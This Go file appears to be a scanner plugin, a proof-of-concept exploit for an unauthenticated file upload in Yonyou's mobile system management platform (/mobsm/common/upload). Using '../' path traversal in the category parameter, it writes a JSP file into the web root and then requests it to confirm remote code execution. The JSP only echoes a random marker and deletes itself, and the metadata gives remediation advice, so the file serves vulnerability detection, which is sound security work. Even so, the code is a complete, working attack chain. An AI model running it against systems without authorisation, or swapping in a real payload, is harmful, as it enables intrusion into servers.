//go:build ignore

// @meta:Name=用友移动系统管理 common/upload 任意文件上传（visitor 路径）
// @meta:Level=critical
// @meta:Description=用友移动系统管理平台 /mobsm/common/upload 接口的 category 参数可指定 ../ 形式的落盘目录，未认证即可将 JSP 文件写入 webapps/nc_web/maupload/apk，文件随后出现在 /maupload/apk/visitor/ 下可被直接请求执行。
// @meta:Description+=本 POC 上传内容为回显随机数字标记并自删除的 JSP 探针（执行后立即删除自身文件），从上传响应中提取 visitor/ 后的实际文件名再回读验证；判定依据为回读响应中出现上传时随机生成的数字标记。
// @meta:Solution=升级到官方修复版本；对 category 参数做白名单校验（禁止 ../ 路径），限制上传目录的脚本解析权限，未认证请求禁止调用上传接口。
// @meta:Lang=java
// @meta:Tags=fileupload,rce
// @meta:Confidence=88
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=Yonyou Mobile Management common/upload Arbitrary File Upload (visitor path)
// @meta:Description.en=The /mobsm/common/upload endpoint of Yonyou mobile management allows an unauthenticated attacker to control the write directory via the category parameter (../ traversal) and drop a JSP webshell-reachable file under /maupload/apk/visitor/. This POC uploads a self-deleting JSP probe echoing a random digit marker and verifies execution by reading it back.
// @meta:Solution.en=Apply the vendor patch; whitelist the category parameter, block path traversal, and disable script execution in upload directories.

package main

import (
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	r1 := scan.RandNum(7)
	r2 := scan.RandNum(7)

	// 步骤1：利用 category 参数遍历写入 JSP 探针（回显随机标记后自删除）
	b := "tsconv" + scan.RandAlpha(12)
	jsp := "<% out.println(\"" + r2 + "\"); new java.io.File(application.getRealPath(request.getServletPath())).delete();%>"
	body := "--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"file\"; filename=\"" + r1 + ".jsp\"\r\n\r\n" +
		jsp + "\r\n" +
		"--" + b + "--\r\n"
	resp := scan.HTTP("POST", base+"/mobsm/common/upload?category=../webapps/nc_web/maupload/apk", map[string]string{
		"Content-Type": "multipart/form-data; boundary=" + b,
	}, body)
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}

	// 步骤2：从上传响应中提取落盘后的实际文件名
	file := scan.RegexExtract(resp.Body, `visitor/([0-9a-zA-Z_-]+)\.jsp`)
	if file == "" {
		return
	}

	// 步骤3：回读验证 JSP 执行
	url3 := base + "/maupload/apk/visitor/" + file + ".jsp"
	resp3 := scan.HTTP("GET", url3, nil, "")
	if resp3.Error != "" || resp3.StatusCode == 0 {
		return
	}

	if resp3.StatusCode == 200 && scan.Contains(resp3.Body, r2) {
		scan.Report(scan.VulnFinding{
			Name:     "用友移动系统管理 common/upload 任意文件上传（visitor 路径）",
			Detail:   "category 参数允许 ../ 目录遍历，未认证上传的 JSP 文件落盘到 /maupload/apk/visitor/ 并被解析执行，导致远程代码执行（探针已自删除）",
			Evidence: "上传响应提取 visitor/" + file + ".jsp，回读命中随机数字标记 " + r2,
			Level:    "critical",
			URL:      url3,
		})
	}
}
